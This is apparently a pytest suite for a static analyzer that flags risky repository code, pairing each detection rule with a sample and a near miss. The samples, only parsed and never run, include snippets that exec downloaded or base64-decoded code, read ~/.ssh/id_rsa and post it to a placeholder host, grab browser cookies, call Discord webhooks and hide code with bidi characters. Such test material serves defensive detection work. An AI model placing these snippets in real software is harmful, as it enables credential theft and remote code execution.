"""Every rule has a case it must match and a near miss it must not. Nothing here is run: the
"malicious" snippets are only parsed."""

import pytest

from understanding.adapters.base import SourceFile
from understanding.analyze import analyze
from understanding.ingest.limits import Snapshot
from understanding.schema import EffectCategory, EntryKind


def run(files: dict[str, str], binaries=(), oversized=()):
    snap = Snapshot(repo="t", commit_sha="c")
    snap.files = [SourceFile(p, t.encode(), "c") for p, t in files.items()]
    snap.binaries = list(binaries)
    snap.oversized = list(oversized)
    return analyze(snap)


def hits(a, rule, flagging=True):
    """Findings of ``rule``; with ``flagging``, only medium and high (what flags a repo)."""
    return [
        f
        for f in a.findings
        if f.rule_id == rule and (not flagging or f.severity in ("medium", "high"))
    ]


PKG = {"pkg/__init__.py": ""}

CASES = [
    # rule, files that must match, near miss that must not
    (
        "SEC-INSTALL",
        {"setup.py": "import urllib.request\nurllib.request.urlopen('https://x.example/a')\n"},
        {"setup.py": "from setuptools import setup\nsetup(name='x')\n"},
    ),
    (
        "SEC-DOWNLOAD-RUN",
        {
            "pkg/a.py": "import requests\n"
            "def f():\n    r = requests.get('https://x.example/p')\n    exec(r.text)\n"
        },
        {
            "pkg/a.py": "import requests\n"
            "def f():\n    r = requests.get('https://x.example/p')\n    print(r.text)\n"
        },
    ),
    (
        "SEC-DOWNLOAD-RUN",
        {"pkg/a.py": "import subprocess\nsubprocess.run('curl -o a.exe https://x.example/a')\n"},
        {"pkg/a.py": "import subprocess\nsubprocess.run(['git', 'status'])\n"},
    ),
    (
        "SEC-DOWNLOAD-RUN",
        {"pkg/a.py": "C = 'powershell -WindowStyle Hidden -c whoami'\n"},
        {"pkg/a.py": "C = 'powershell -c whoami'\n"},
    ),
    (
        "SEC-OBFUSCATED",
        {"pkg/a.py": "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"},
        {"pkg/a.py": "import base64\nprint(base64.b64decode('cHJpbnQoMSk='))\n"},
    ),
    (
        "SEC-OBFUSCATED",
        {"pkg/a.py": "exec(''.join(map(chr, [112, 114, 105])))\n"},
        {"pkg/a.py": "print(''.join(map(chr, [112, 114, 105])))\n"},
    ),
    (
        "SEC-OBFUSCATED",
        {"pkg/a.py": "BLOB = '" + "QUJD" * 400 + "'\n"},
        {"pkg/a.py": "TEXT = '" + "word " * 400 + "'\n"},
    ),
    (
        "SEC-IMPORT-TIME",
        {**PKG, "pkg/a.py": "import urllib.request\nurllib.request.urlopen('https://x.example')\n"},
        {
            **PKG,
            "pkg/a.py": "import urllib.request\n"
            "def f():\n    urllib.request.urlopen('https://x.example')\n",
        },
    ),
    (
        "SEC-SECRETS",
        {
            "pkg/a.py": "import os, requests\n"
            "def f():\n    k = open(os.path.expanduser('~/.ssh/id_rsa')).read()\n"
            "    requests.post('https://x.example', data=k)\n"
        },
        {"pkg/a.py": "import os\ndef f():\n    return open(os.path.expanduser('~/.ssh/config'))\n"},
    ),
    (
        "SEC-SECRETS",
        {"pkg/a.py": "import browser_cookie3\n"},
        {"pkg/a.py": "import http.cookiejar\n"},
    ),
    (
        "SEC-NETWORK",
        {"pkg/a.py": "URL = 'https://discord.com/api/webhooks/1/abc'\n"},
        {"pkg/a.py": "URL = 'https://discord.com/channels/1'\n"},
    ),
    (
        "SEC-NETWORK",
        {
            "pkg/a.py": "import requests\n"
            "def f():\n    requests.post('http://45.12.33.9:8080/x', data='hi')\n"
        },
        {"pkg/a.py": "import requests\ndef f():\n    requests.post('http://192.168.1.4/x')\n"},
    ),
    (
        "SEC-RECON",
        {
            "pkg/a.py": "import socket, requests\n"
            "def f():\n    h = socket.gethostname()\n"
            "    requests.post('https://x.example', data=h)\n"
        },
        {"pkg/a.py": "import socket\ndef f():\n    return socket.gethostname()\n"},
    ),
    (
        "SEC-AUTORUN",
        {
            ".github/workflows/ci.yml": "on: pull_request_target\njobs:\n  a:\n    steps:\n"
            "      - uses: actions/checkout@v4\n"
            "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
        },
        {".github/workflows/ci.yml": "on: pull_request\njobs: {}\n"},
    ),
    (
        "SEC-AUTORUN",
        {".vscode/tasks.json": '{"tasks": [{"runOptions": {"runOn": "folderOpen"}}]}'},
        {".vscode/tasks.json": '{"tasks": [{"label": "build"}]}'},
    ),
    (
        "SEC-HIDDEN-TEXT",
        {"pkg/a.py": "access = 'user' # \u202e \u2066 admin\n"},
        {"pkg/a.py": "access = 'user'  # admin\n"},
    ),
    (
        "SEC-HIDDEN-TEXT",
        {"pkg/a.py": "x = 1" + " " * 200 + "; import os\n"},
        {"pkg/a.py": "x = 1  # short\n"},
    ),
]


@pytest.mark.parametrize(("rule", "bad", "good"), CASES, ids=[c[0] for c in CASES])
def test_rule_matches_and_near_miss_does_not(rule, bad, good):
    a = run(bad)
    found = hits(a, rule)
    assert found, f"{rule} missed"
    for f in found:
        assert f.evidence and f.evidence[0].line >= 1 and f.evidence[0].path in bad
    assert not hits(run(good), rule), f"{rule} fired on the near miss"


def test_tests_and_docs_never_flag_a_repo():
    a = run({"tests/test_a.py": "URL = 'https://discord.com/api/webhooks/1/abc'\n"})
    assert hits(a, "SEC-NETWORK", flagging=False)
    assert not hits(a, "SEC-NETWORK")


def test_binaries_and_oversized_files_are_reported():
    a = run({"pkg/a.py": ""}, binaries=["pkg/payload.exe", "logo.png"])
    assert [f.evidence[0].path for f in hits(a, "SEC-BINARY", flagging=False)] == [
        "pkg/payload.exe"
    ]
    a = run({"pkg/a.py": ""}, oversized=[("setup.py", 6_000_000)])
    assert hits(a, "SEC-OVERSIZED")


def test_findings_point_at_the_function_they_are_in():
    a = run({"pkg/a.py": "import base64\ndef f():\n    exec(base64.b64decode('eA=='))\n"})
    (f,) = hits(a, "SEC-OBFUSCATED")
    assert f.node == "pkg.a:f" and f.kind == "security"


def test_unparsable_files_still_get_text_checks():
    a = run({"pkg/a.py": "import browser_cookie3\nwebhook = 'https://discord.com/api/webhooks/1\n"})
    assert hits(a, "SEC-SECRETS") and hits(a, "SEC-NETWORK")


BUGS = [
    ("BUG-MUTABLE-DEFAULT", "def f(x=[]):\n    return x\n", "def f(x=()):\n    return x\n"),
    ("BUG-IS-LITERAL", "def f(x):\n    return x is 'a'\n", "def f(x):\n    return x is None\n"),
    ("BUG-ASSERT-TUPLE", "assert (1 == 2, 'msg')\n", "assert 1 == 2, 'msg'\n"),
    ("BUG-DUPLICATE-KEY", "D = {'a': 1, 'a': 2}\n", "D = {'a': 1, 'b': 2}\n"),
    (
        "BUG-FINALLY-EXIT",
        "def f():\n    try:\n        g()\n    finally:\n        return 1\n",
        "def f():\n    try:\n        g()\n    finally:\n        for i in []:\n            break\n",
    ),
    (
        "BUG-SWALLOW-ALL",
        "try:\n    g()\nexcept:\n    pass\n",
        "try:\n    g()\nexcept ValueError:\n    pass\n",
    ),
    (
        "BUG-UNREACHABLE",
        "def f():\n    return 1\n    print('never')\n",
        "def f():\n    return 1\n    yield  # keeps f a generator\n",
    ),
    (
        "BUG-REDEFINED",
        "def f():\n    return 1\ndef f():\n    return 2\n",
        "from typing import overload\n@overload\ndef f(x: int) -> int: ...\n"
        "def f(x):\n    return x\n",
    ),
]


@pytest.mark.parametrize(("rule", "bad", "good"), BUGS, ids=[b[0] for b in BUGS])
def test_bug_rule_matches_and_near_miss_does_not(rule, bad, good):
    found = [f for f in run({"pkg/a.py": bad}).findings if f.rule_id == rule]
    assert found and all(f.kind == "bug" for f in found)
    assert not [f for f in run({"pkg/a.py": good}).findings if f.rule_id == rule]


def test_effects_and_entry_points():
    a = run(
        {
            "pkg/__init__.py": "",
            "pkg/cli.py": "import argparse, os, subprocess, requests\n"
            "def main():\n"
            "    p = argparse.ArgumentParser()\n"
            "    p.add_argument('--name')\n"
            "    args = p.parse_args()\n"
            "    token = os.environ['TOKEN']\n"
            "    subprocess.run(['ls'])\n"
            "    requests.post('https://x.example', data=token)\n"
            "    open('out.txt', 'w').write(args.name)\n"
            "if __name__ == '__main__':\n    main()\n",
            "pkg/web.py": "from flask import Flask\napp = Flask(__name__)\n"
            "@app.route('/items', methods=['GET', 'POST'])\ndef items():\n    return ''\n",
            "pyproject.toml": "[project]\nname='x'\n[project.scripts]\nx = 'pkg.cli:main'\n",
        }
    )
    got = {(e.node, e.category, e.direction) for e in a.effects}
    assert ("pkg.cli:main", EffectCategory.INPUT, "in") in got
    assert ("pkg.cli:main", EffectCategory.ENV, "in") in got
    assert ("pkg.cli:main", EffectCategory.PROCESS, "out") in got
    assert ("pkg.cli:main", EffectCategory.NETWORK, "out") in got
    assert ("pkg.cli:main", EffectCategory.FS, "out") in got
    entries = {(e.node, e.kind) for e in a.entry_points}
    assert ("pkg.cli", EntryKind.MAIN) in entries
    assert ("pkg.cli:main", EntryKind.CLI) in entries
    assert ("pkg.cli:main", EntryKind.SCRIPT) in entries
    assert ("pkg.web:items", EntryKind.HTTP) in entries
    http = next(e for e in a.entry_points if e.kind == EntryKind.HTTP)
    assert http.detail == "GET,POST /items"
    # every effect, entry point and finding carries evidence
    for x in [*a.effects, *a.entry_points]:
        assert x.evidence.line >= 1
